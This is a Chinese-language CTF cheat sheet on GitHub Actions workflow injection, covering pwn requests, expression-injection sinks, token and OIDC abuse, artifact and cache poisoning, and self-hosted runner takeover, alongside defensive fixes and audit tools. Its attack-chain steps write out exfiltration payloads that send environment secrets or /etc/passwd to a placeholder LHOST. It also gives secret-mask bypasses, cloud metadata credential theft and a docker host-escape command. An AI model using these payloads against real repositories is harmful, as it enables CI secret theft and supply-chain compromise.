---
title: "CTF Web - GitHub Actions 工作流注入"
categories: ["web"]
topics:
  - "pull_request_target 与 fork 代码执行（pwn request）"
  - "github.event.* 表达式注入到 run/env/with 三类 sink"
  - "GITHUB_TOKEN 权限、secrets 掩码与 OIDC 换凭据"
  - "artifact / cache 投毒与 workflow_run 信任链"
  - "self-hosted runner 的持久化与横向"
signals:
  - "工作流含 on: pull_request_target 且 checkout 了 head.sha"
  - "run: 中出现 ${{ github.event.pull_request.title }} 或 github.head_ref"
  - "permissions: write-all，或 job 级 contents: write / id-token: write"
  - "workflow_run 触发后直接 actions/download-artifact 并执行产物"
  - "runs-on: self-hosted，日志出现 /home/runner/_work 与 Runner.Listener"
  - "日志中出现 ghs_ 前缀的 GITHUB_TOKEN，或 ##[debug] 展开的命令原文"
  - "actions/download-artifact 版本低于 v4.1.3，且 path 指向仓库根"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - GitHub Actions 工作流注入

> **适用版本**：GitHub Actions 现行托管 runner（Ubuntu 22.04/24.04）与 self-hosted runner 2.30x；`actions/checkout` v3–v4、`upload/download-artifact` v3–v4、`actions/cache` v3–v4
> **最后更新**：2026-12-13
> **覆盖**：事件模型差异、表达式注入定式、pwn request 链、token/OIDC、artifact 与 cache 投毒、runner 持久化
> **参考**：GitHub Actions 官方文档、GitHub Security Lab 研究、actionlint、NVD

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 判读：看到这些特征就锁定注入面

- 看到 `on: pull_request_target`，说明该工作流在 base 仓库上下文运行：能读 secrets、能拿可写 `GITHUB_TOKEN`，且 fork 的 PR 也会触发——这是绝大多数"CI 拿 flag"题的根。
- 看到 `run:` 行里出现 `${{ github.event.pull_request.title }}`、`.body`、`github.head_ref`、`github.event.issue.title`、`github.event.comment.body`，说明表达式在 shell 解析前被拼进脚本，攻击者可控文本直接变命令。
- 看到 `actions/checkout` 带 `with: ref: ${{ github.event.pull_request.head.sha }}` 且触发事件是 `pull_request_target`，说明"checkout 不可信代码 + 特权上下文"两个条件同时成立，pwn request 成立。
- 看到 `permissions: write-all` 或 job 级 `contents: write`、`pull-requests: write`、`id-token: write`，说明 token 不是只读，可 push、发 release、或换云 OIDC 凭据。
- 看到 `workflow_run:` 触发且下游 `actions/download-artifact` 后直接 `chmod +x` / `bash ./x.sh`，说明未受信产物进入特权运行，属于 artifact 投毒的典型形态。
- 看到 `runs-on: self-hosted`，说明 runner 是长生命周期主机：`/home/runner/_work`、`/home/runner/_diag`、`Runner.Listener` 都可读写，横向价值远高于托管 runner。
- 看到日志里有 `##[group]Run ...` 紧跟命令原文、或 `##[debug]` 行，说明 shell 展开后的真实命令可见，可直接确认注入是否生效。
- 看到日志里出现 `ghs_` 前缀字符串，说明 `GITHUB_TOKEN` 已泄露到输出；`ghp_`/`github_pat_` 则是 PAT 泄露，权限通常更大。
- 看到 `actions/download-artifact` 版本是 v3 或 v4.1.3 以下且 `path: .`，说明存在路径穿越/覆盖仓库文件的面（v4.1.3 起修复）。
- 看到 reusable workflow 调用里写 `secrets: inherit`，说明子工作流拿到调用方全部 secrets，横向一层就够。
- 看到 `environment: production` 只挂在 deploy job 上，说明其它 job 不受环境保护规则（人工审批）约束，注入点可以绕开审批。
- 看到 `on:` 里有 `issue_comment` / `issues` / `discussion_comment`，说明无需 PR 权限即可触发，issue 标题就是注入载体。

- 看到 `pull_request_target` 工作流里 `actions/checkout@v2`（默认 `persist-credentials: true`），说明 PR 代码可直接用凭据 `git push`。
- 看到 `actions/cache` 的 `key` 不含 `github.sha` 或 `github.ref`，说明 cache 跨分支共享，PR 能预置主分支会 restore 的内容。
- 看到 `echo "..." >> $GITHUB_ENV` 且右侧含 `${{ }}`，说明可注入环境变量（多行、`NODE_OPTIONS`、`BASH_ENV` 都是入口）。

### 决策：从信号到下一步

- `pull_request_target` + PR head checkout → 直接走 pwn request：改 PR 里的构建脚本或 `postinstall`，不需要绕沙箱。
- 只有普通 `pull_request` → fork 场景下没有 secrets、token 只读，改走 `workflow_run` 信任链或 cache 投毒，别在原地试 `env | grep SECRET`。
- 注入点在 `run:` → 用 shell 元字符（`;`、`$()`、反引号）闭合；注入点在 `env:`/`with:` → 先确认下游是否把它当命令行参数，否则只是数据污染。
- 注入点在 `actions/github-script` 的 `script:` → 直接写 JS，不用管 shell 转义，`require('child_process')` 在托管 runner 上可用。
- 能拿到可写 token 且有 `contents: write` → 优先改 workflow 文件做持久化（受分支保护限制），否则用 token 读私有仓库其它内容。
- 目标是 self-hosted → 打法从"读 flag"改成"拿宿主机"：`_diag` 日志、`~/.ssh`、`~/.aws`、docker socket、内网地址。
- 只有 artifact 上传/下载能力 → 用 base64/hex 绕 secret 掩码（掩码只匹配原文），把 `env` 全量塞进 artifact。

### 补测清单（按序执行，命中即止）

1. `gh api repos/O/R/contents/.github/workflows | jq -r '.[].name'`，列出所有工作流文件。
2. `grep -n 'pull_request_target\|workflow_run\|self-hosted' .github/workflows/*.yml`，先定事件与执行环境。
3. `grep -nE '\$\{\{\s*github\.(event|head_ref)' .github/workflows/*.yml`，定表达式 sink。
4. `grep -n 'permissions:' -A3 .github/workflows/*.yml`，定 token 权限。
5. `gh api repos/O/R/actions/runs --jq '.workflow_runs[0] | {name,event,conclusion}'`，确认最近一次触发的真实事件类型。
6. `git log -p -- .github/workflows | grep -n 'secrets\.'`，从历史 diff 里找被删掉的硬编码 secret。

## 核心知识点

### 1. 事件模型：pull_request 与 pull_request_target

- `pull_request`：在 PR 的合并提交上运行，fork PR 的 `GITHUB_TOKEN` 只读、**没有** secrets，默认不能写仓库。
- `pull_request_target`：在 base 分支上下文运行，**有** secrets 与可写 token，fork PR 也会触发——设计目的是给"打标签/评论"这类需要写权限的自动化用。
- 危险组合只有一种：`pull_request_target` + 显式 checkout PR head（`ref: ${{ github.event.pull_request.head.sha }}` 或 `github.head_ref`）。仅触发但不 checkout，攻击者代码不会执行。
- `workflow_run`：由另一个工作流完成后触发，运行在默认分支上下文，有 secrets；若它消费上游产物而不校验来源，等于把特权借给不可信输入。
- `issue_comment` / `issues`：任何能开 issue 的人都能触发，`github.event.comment.body` 是最容易被忽视的注入源。
- `workflow_dispatch` / `repository_dispatch` 需要写权限或 token，CTF 里通常是"已拿到低权凭据后的第二步"。
- 事件上下文里 `github.event.*` 全部来自不可信输入（PR 标题、分支名、issue 正文、review 评论），而 `github.repository`、`github.sha` 由平台保证。
- 分支名（`github.head_ref`）允许 `$`、`(`、`)`、`;`、反引号，只有空格和 `~^:?*[\` 被 git 禁止——所以分支名是合法注入载体。

| 事件 | secrets 可用 | token 默认权限 | fork 可触发 |
| --- | --- | --- | --- |
| `pull_request`（fork） | 否 | 只读 | 是 |
| `pull_request_target` | 是 | 可写 | 是 |
| `workflow_run` | 是 | 可写 | 间接（上游被触发即可） |
| `issue_comment` | 是 | 可写 | 是（任何能评论的人） |
| `push` | 是 | 可写 | 否（需仓库写权限） |

### 2. 表达式注入：三类 sink 与定式

- 求值顺序：YAML 解析 → `${{ }}` 表达式求值 → 结果拼进脚本字符串 → shell/JS 再解析。第二层拼接就是注入点。
- sink 一 `run:`：`run: echo "${{ github.event.issue.title }}"`，标题写成 `"; id; #` 即执行 `id`。
- sink 二 `env:`：`env: T: ${{ github.event.issue.title }}` 后 `run: echo "$T"` 是安全的，因为值不参与脚本解析——这是官方推荐的修复定式。
- sink 三 `with:`：传给 action 的输入若被 action 内部拼进 shell（如 `run: ${{ inputs.cmd }}` 的复合 action），仍是注入，只是多一跳。
- sink 四 `actions/github-script` 的 `script:`：JS 上下文，`${{ }}` 结果被拼进 JS 源码，`'); require('child_process').execSync('id'); //` 即可。
- 修复定式：中间变量走 `env:`，脚本里只用 `"$VAR"`；或者用 `github-script` 的 `context` 对象而不是字符串插值。
- `if:` 里的表达式不经过 shell，但可导致逻辑绕过（如 `if: ${{ github.event.issue.title == 'x' }}` 被构造为真）。
- `${{ }}` 出现在 YAML 的 key 或 action 版本号位置时，会被当成字面量处理，多数情况下不可注入。

```yaml
# 脆弱写法：标题直接进入 shell
on: issue_comment
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: echo "New comment: ${{ github.event.comment.body }}"
```

```yaml
# 安全写法：表达式只进 env，脚本只引用变量
on: issue_comment
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - env:
          BODY: ${{ github.event.comment.body }}
        run: echo "New comment: $BODY"
```

### 3. pwn request：checkout 不可信代码

- 定式：`pull_request_target` + `actions/checkout` 的 `ref` 指向 PR head + 后续执行构建命令（`npm ci`、`make`、`pytest`）。
- 利用点不必是显式 `run:`：`npm ci` 会执行依赖的 `postinstall`，`pip install -e .` 会执行 `setup.py`，`make` 会读 Makefile——PR 里改任意一个文件即可。
- 更隐蔽的载体：`.github/workflows` 之外的文件（`package.json` 的 scripts、`tox.ini`、`conftest.py`）、以及 `actions/checkout` 的 `submodules` 拉进来的子模块。
- 执行环境有 secrets：`env` 里直接能读到 `${{ secrets.FLAG }}` 或部署密钥，`curl -d "$(env)" http://attacker/` 即可外带。
- 分支保护不影响这条链：工作流跑在 base 上下文，PR 本身不需要被合并。
- 修复方式：`pull_request_target` 只做评论/打标签，不要 checkout head；需要构建时改用 `pull_request` + 无 secrets 的两段式（build 上传 artifact，`workflow_run` 消费并校验）。
- 判断是否真能执行：看 PR 的 checks 里是否出现该 workflow 的运行记录，以及日志中是否出现 PR 分支的 commit sha。

### 4. GITHUB_TOKEN、secrets 与 OIDC

- `GITHUB_TOKEN` 是每次运行自动注入的短期 token，前缀 `ghs_`，权限由 `permissions:` 与仓库/组织默认值共同决定。
- 2023 年后新建仓库的默认权限改为只读（`contents: read`），但老仓库仍可能是 `write-all`——必须显式看 `permissions:` 而不是猜。
- `secrets` 在日志里按原文精确掩码：`echo $SECRET` 显示 `***`，但 `echo $SECRET | base64` 或 `xxd` 后的派生值**不**被掩码，这是最常用的绕过。
- 多行 secret 与 JSON 结构同样会整体掩码；拆分（`${SECRET:0:8}`）后就不再匹配，属于同一类绕过。
- `id-token: write` + `ACTIONS_ID_TOKEN_REQUEST_URL` / `ACTIONS_ID_TOKEN_REQUEST_TOKEN` 可换 OIDC token，再向云厂商 STS 换临时凭据——CTF 里等价于直接拿云权限。
- PAT（`ghp_`、`github_pat_`）泄露的权限超出当前仓库，优先找 `~/.git-credentials`、`~/.config/gh/hosts.yml`、环境变量 `GH_TOKEN`。
- `pull_request` 的 fork 运行里 `secrets` 上下文为空，`env | grep -i secret` 只会拿到空值——别把它当"没有 secret"。
- `GITHUB_TOKEN` 不能跨仓库，但可读当前仓库的所有内容（含私有 workflow 与 release 资产）。

### 5. artifact 与 cache 投毒

- artifact 以"名称"索引：同名 artifact 在多次上传时行为随版本变化（v4 默认报错，旧版覆盖），下游 `download-artifact` 按名字取，可能拿到攻击者的产物。
- 跨 run 取 artifact 需要 `run-id` + token；`workflow_run` 场景下这正好是"特权工作流取不可信产物"的标准通路。
- `download-artifact` 的 `path` 若为仓库根（`path: .`），且压缩包内含 `../../` 条目，可覆盖工作流后续要执行的脚本（v4.1.3 / v3.0.2 修复）。
- cache 的作用域是分支：PR 分支写入的 cache 在 base 分支 restore 时可能命中（同 key 或 `restore-keys` 前缀），于是"不可信 PR 预置缓存，主分支发布流程加载"成立。
- 高价值缓存目标：`node_modules`、`~/.cache/pip`、`~/.m2`、`~/.gradle`、Go module cache、编译产物目录。
- cache 投毒不需要 secrets，只需要一次能写 cache 的运行——fork PR 通常就够。
- 防御侧看 `actions/cache` 的 `key` 是否包含 `github.sha` 或 `github.ref`；包含则 PR 与主分支天然隔离，不包含则可污染。
- artifact 的 `retention-days` 与 `if-no-files-found` 不影响投毒，只影响取证时间窗。

### 6. self-hosted runner 的持久化

- 托管 runner 每次是全新虚拟机，self-hosted 是长驻主机：`/home/runner/_work/<repo>/<repo>` 复用，`_diag` 保留历史日志。
- 持久化手法：改 `~/.bashrc`、`~/.profile`、`Runner.Listener` 二进制、`_work/_actions` 下缓存的 action、systemd unit。
- `_diag/Runner_*.log` 常含历史 job 的环境变量、命令与 token（已脱敏但派生值未必），是取证与横向的金矿。
- runner 通常在云 VPC 内：可访问 `169.254.169.254` 的 IMDS，或 K8s 的 `serviceaccount` token，一步到云。
- runner 用户常有 docker 组权限或 sudo（安装依赖需要），`docker run -v /:/host` 即宿主机 root。
- 工作流里 `runs-on: [self-hosted, linux]` 的标签可被任意有 workflow 写权限的人选择，等于"把代码调度到内网机器"。
- 托管 runner 也非绝对隔离：同一 VM 上并发的 job 共享内核与 `/tmp`，容器化 job 之间的隔离依赖 Docker 默认配置。
- 判断是否 self-hosted：日志头部 `Runner name:`、`Runner group:`、`Operating System:` 与托管镜像的固定命名不同。

### 7. 日志、artifact 与取证面

- 运行日志：`gh run view <id> --log`，每行带 `job`、`step`、时间戳三段；无 token 时只能看页面渲染版。
- `##[group]`/`##[endgroup]` 是步骤分组，`##[command]` 回显真正执行的命令行——注入是否闭合就看这一行。
- 打开 `ACTIONS_STEP_DEBUG=true`（repository secret）会输出 `##[debug]`，暴露 token 请求 URL 与环境变量名。
- secret 掩码是逐字匹配 `***`：长度、编码、切片变化的值不再掩码，取证时注意掩码行附近漏出的派生值。
- artifact 在运行页可下 zip；`gh api /repos/O/R/actions/artifacts/<id>/zip` 需 token，先 `unzip -l` 看清单再解。
- cache 没有下载接口，但 self-hosted 上 `~/.cache`、`_work/_temp` 直接可读，等于离线取证。
- 工作流定义随提交变化：`git log -p -- .github/workflows/x.yml` 能看到被删的 secrets 引用与旧触发器。
- 组织审计日志 `GET /orgs/O/audit-log` 记录 `workflow_run.created`、`protected_branch.policy_override`，可还原时间线。
- 判断 runner 类型：日志头部 `Runner name`/`Runner group` 与托管镜像固定的 `GitHub Actions 2.x` 字样不同。

## 攻击链与解题流程

### Step 1 枚举工作流与触发面

**目的**：拿到全部 workflow 文件，确认哪些事件能让外部输入进入运行。
**命令**：`gh api repos/O/R/contents/.github/workflows --jq '.[].path' | xargs -I{} gh api repos/O/R/contents/{} --jq .content | base64 -d`
**失败分支**：私有仓库无 token 时，从 PR 页面的 checks、Actions 运行列表（`/actions/runs` 若可读）或泄露的构建日志反推工作流名；也可用 `git log --all -- .github/` 在克隆到的仓库里翻历史版本。

### Step 2 定位 trigger → sink 的路径

**目的**：确认外部可控字段是否真的流到 shell/JS 执行点。
**命令**：`grep -nE 'pull_request_target|workflow_run|issue_comment|\$\{\{\s*github\.' .github/workflows/*.yml`
**失败分支**：全是 `pull_request` 时，检查是否有 `workflow_run` 下游、cache 的 `restore-keys`、artifact 名称复用；三条都没有则转向"同仓库分支 PR"（有写权限的内部人场景，secrets 直接可用）。

### Step 3 构造注入载荷

**目的**：把可控文本变成命令执行，并确保不破坏 YAML/JSON 结构。
**命令**：`gh pr create --title '"; curl -d "$(env|base64 -w0)" http://LHOST/x; #' --body x`；分支名场景用 `git checkout -b '$(curl -d@/etc/passwd http://LHOST/b)'`
**失败分支**：`run:` 里有引号包裹导致闭合失败时，改用 `$(...)` 或反引号；sink 在 `with:` 时改为污染 action 输入的默认值；sink 在 `github-script` 时改写成 JS 语句；全部失败则回到 pwn request，从 PR 文件内容下手（`package.json` 的 `postinstall`）。

### Step 4 取 secrets / 提权

**目的**：把代码执行换成 flag 或可用凭据。
**命令**：`run: env | base64 -w0 | curl -d @- http://LHOST/e`，或 `gh api /repos/O/R/actions/artifacts --jq '.artifacts[].name'` 后下载产物
**失败分支**：`pull_request` 无 secrets 时，把注入结果写进 artifact 或 cache，等 `workflow_run` 的特权运行消费；有 `id-token: write` 时改打 `$ACTIONS_ID_TOKEN_REQUEST_URL` 换 OIDC；有可写 token 时用 `gh api` 改 workflow 做持久化（受分支保护则改 release/issue）。

### Step 5 落地与横向

**目的**：稳定回连、判断 runner 类型、找内网与宿主机。
**命令**：`run: ls -la /home/runner/_diag /home/runner/_work; cat ~/.ssh/* 2>/dev/null; curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/`
**失败分支**：托管 runner 无内网时，只做外带与 token 复用；self-hosted 上无外网则用 `docker`/`sudo` 提权到宿主机；K8s 环境读 `/var/run/secrets/kubernetes.io/serviceaccount/token` 打 API Server 列 secret 取 flag。

## 常见变体与绕过

- **issue_comment 注入**：无需 PR 权限，评论正文进 `run:`；判据是评论后工作流被触发且日志出现命令回显。
- **分支名注入（`github.head_ref`）**：分支名允许 `$()`；判据是 PR 的分支名出现在失败日志的 `git checkout` 行里且被展开执行。
- **`GITHUB_ENV` 多行注入**：`echo "X=${{ ... }}" >> $GITHUB_ENV` 被换行截断，可注入 `NODE_OPTIONS`/`BASH_ENV`；判据是后续 step 的环境变量出现异常键。
- **`workflow_run` 产物信任**：下游不校验上游 `head_branch`；判据是 fork PR 触发的上游产物被特权下游执行。
- **cache 投毒**：`restore-keys` 前缀共享，PR 预置恶意 `node_modules`；判据是主分支发布流程的依赖哈希与 PR 一致但行为异常。
- **artifact 覆盖**：同名 artifact + `path: .` 解压覆盖脚本；判据是解压后工作区文件的 mtime 变化与内容差异。
- **`github-script` JS 注入**：`script:` 里拼表达式，直接 `require('child_process')`；判据是脚本报错行显示注入的 JS 片段。
- **供应链 action 投毒**：第三方 action 的 tag 被移动或仓库被入侵（如 2025 年 `tj-actions/changed-files` 事件，CVE-2025-30066），日志里直接吐出 CI secrets；判据是 action 行为突变且版本 tag 指向新 commit。
- **`download-artifact` 路径穿越**：压缩包内 `../` 条目写出目标目录（v4.1.3 前）；判据是工作区出现非预期路径文件。
- **同仓库分支 PR**：非 fork 的分支 PR 在 `pull_request` 下也有 secrets；判据是 `github.event.pull_request.head.repo.fork == false`。
- **environment 审批绕过**：保护规则只绑在 deploy job，注入点放在前置 job；判据是前置 job 直接拿到环境级 secret 而不触发人工审批。
- **reusable workflow `secrets: inherit`**：子工作流继承全部 secrets；判据是子工作流 `env` 里出现调用方才有的键。
- **`GITHUB_PATH` 注入**：把攻击者目录写进 PATH，后续 step 的 `python`/`node` 被劫持；判据是 `which python` 指向非系统路径。
- **`workflow_call` 的 inputs 注入**：可复用工作流把 `inputs.*` 直接拼进 `run:`；判据是调用方传 `;id;` 后子工作流日志出现执行。
- **`paths` 过滤绕过**：`paths` 只按文件匹配，PR 同时改 workflow 与源码可让过滤失效；判据是同一次运行里既有源码 diff 又有执行。

## 工具与脚本模板

- `gh`（GitHub CLI）：`gh api` 读仓库内容、`gh run list/view --log` 看运行日志、`gh pr create` 造注入 PR。
- `act`：本地跑 workflow，`act -j build -e event.json` 复现事件上下文；注意它不模拟 `pull_request_target` 的权限差异。
- `actionlint`：静态检查 workflow，能标出表达式注入与 shellcheck 告警，`actionlint -shellcheck= -color`。
- `zizmor`：专门审计 Actions 安全配置，`zizmor .github/workflows/` 直接报 `template-injection`、`unpinned-uses`。
- `yq`：结构化查 YAML，`yq '.jobs[].steps[].run' .github/workflows/*.yml` 只抽执行行。
- `jq`：解 `gh api` 的 JSON，`jq -r '.workflow_runs[] | [.name,.event,.conclusion] | @tsv'`。
- `git log -p -- .github/workflows`：看工作流的版本演进，找被删的硬编码 secret 与旧触发方式。
- `gitleaks` / `trufflehog`：扫仓库与历史提交里的 `ghs_`/`ghp_`/AK，`gitleaks detect --source . -v`。
- `shellcheck`：验证注入 payload 在 shell 层的闭合是否正确，减少盲打。
- `curl`：手工触发 `repository_dispatch`（`POST /repos/O/R/dispatches`，需 token）。
- `docker`：在 self-hosted runner 上做提权与横向，`docker run -v /:/host alpine chroot /host`。
- `nc -lvnp 8080`：外带接收端，配合 base64 绕掩码。

```python
#!/usr/bin/env python3
# 依赖: pyyaml  (pip install pyyaml)
# 用途: 批量定位 pull_request_target + 表达式 sink
import glob, re, yaml

SINK = re.compile(r'\$\{\{\s*github\.(event|head_ref)')
for f in glob.glob('.github/workflows/*.y*ml'):
    wf = yaml.safe_load(open(f, encoding='utf-8')) or {}
    on = wf.get('on', wf.get(True))          # YAML 1.1 里 on 会被解析成 True
    print(f, '| on =', on if not isinstance(on, dict) else list(on))
    if 'pull_request_target' in str(on):
        print('  [!] 特权事件，检查是否 checkout PR head')
    for jid, job in (wf.get('jobs') or {}).items():
        for st in (job.get('steps') or []):
            run = st.get('run') or ''
            if SINK.search(run):
                print('  [sink]', jid, '|', ' '.join(run.split())[:90])
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| fork PR 里 `env` 看不到 secret | `pull_request` 对 fork 不注入 secrets | 换 `pull_request_target`/`workflow_run`，或找同仓库分支 PR |
| 注入后日志只有字面量 | 表达式进了 `env:` 但脚本用了 `${{ }}` 二次插值 | 改用 `"$VAR"` 引用，确认 sink 到底在哪一层 |
| `${{ }}` 在 `if:` 里报错 | `if` 是表达式上下文，不能再套 `${{ }}` | 去掉外层 `${{ }}`，直接写条件 |
| 日志里 secret 显示 `***` | 平台按原文精确掩码 | base64/hex/切片后再输出 |
| `permissions:` 没写却仍有写权限 | 仓库/组织默认权限仍是 `write-all` | 以实际 `gh api /repos/O/R` 写操作成功与否为准 |
| artifact 下载不到 | 跨 run 需要 `run-id` + token | 用 `gh api` 取 artifact 或加 `github-token` 输入 |
| `act` 本地跑不出漏洞 | act 不模拟 fork token 与 secrets 语义 | 以托管 runner 的真实日志为准，只在本地验语法 |
| 分支名注入失败 | 分支名被 GitHub UI 拒绝或字符被过滤 | 改用 PR 标题/issue 正文，或用 API 建 ref |

- 验证：`gh run view <id> --log` 里能看到注入命令的实际输出（如 `uid=1001`），才算执行成功；PR 被触发不算。
- 验证：`gh api repos/O/R/actions/runs/<id>` 的 `event` 字段确为 `pull_request_target`，才算特权上下文成立。
- 验证：`env` 里能读到 `GITHUB_TOKEN` 且 `gh api user` 成功，才算 token 可用（只读 token 只能读）。
- 验证：self-hosted 场景下 `hostname` 与 runner 名一致、且 `docker ps` 可执行，才算拿到宿主机面。
- 验证：cache 投毒后主分支运行的依赖目录里存在预期外的文件（如多出的 `.node`），才算投毒生效。
- 验证：`permissions:` 声明与实际写操作一致（能 push 才算 `contents: write`），别只看 YAML。

## 进阶方向

- `pull_request_target` 的"只读 checkout"变体：验证 `ref` 指向 base 分支但 `submodules: recursive` 拉 PR 子模块时，是否仍会执行不可信代码。
- `workflow_run` 的信任边界面：构造上游 `head_branch` 为 fork 分支、下游用 `github.event.workflow_run.head_sha` 检出的场景，实测哪一步开始不可信。
- cache 作用域实验：在同一仓库用 PR 分支写 `restore-keys` 前缀 cache，再在默认分支 restore，确认 GitHub 的 cache 分支可见性规则。
- OIDC 换取链：在 `id-token: write` 的 job 里抓 `ACTIONS_ID_TOKEN_REQUEST_URL`，验证无云厂商信任策略时 token 能换到什么。
- runner 持久化检测：在 `_diag` 与 `_work` 布置文件后触发下一次 job，验证哪些目录会被清理、哪些会跨 run 保留。
- 不可变 action 供应链：验证 `uses: owner/repo@<sha>` 与 `@v3` 的差异，构造 tag 移动后的行为变化（参考 tj-actions 事件）。
- 检测侧：审计日志（`audit_log` API）里 `action: workflow_run.created` 与 `actor` 的关系，做"从日志还原攻击链"的题。

- 验证 `actions/checkout` 的 `persist-credentials: false` 是否真的让 `git push` 失败，从而量化 token 暴露面。
- 验证 `download-artifact` 的 `merge-multiple` 与同名 artifact 组合行为，构造完整的覆盖链。
- 验证 fork PR 的 `pull_request_target` token 是否真可写：用 `gh api -X POST` 打一个 tag，看 403 还是 201。

## 参考来源

- GitHub Docs：Actions 文档总览：https://docs.github.com/en/actions （访问于 2026-12-13）
- GitHub Docs：Security hardening for GitHub Actions：https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions （访问于 2026-12-13）
- GitHub Docs：Automatic token authentication：https://docs.github.com/en/actions/security-guides/automatic-token-authentication （访问于 2026-12-13）
- GitHub Docs：Events that trigger workflows：https://docs.github.com/en/actions/reference/events-that-trigger-workflows （访问于 2026-12-13）
- GitHub Security Lab：Preventing pwn requests：https://securitylab.github.com/research/github-actions-preventing-pwn-requests/ （访问于 2026-12-13）
- NVD：CVE-2025-30066（tj-actions/changed-files 供应链事件）：https://nvd.nist.gov/vuln/detail/CVE-2025-30066 （访问于 2026-12-13）
- actions/checkout 仓库：https://github.com/actions/checkout （访问于 2026-12-13）
- actionlint（workflow 静态检查）：https://github.com/rhysd/actionlint （访问于 2026-12-13）
- zizmor（Actions 安全审计）：https://github.com/woodruffw/zizmor （访问于 2026-12-13）
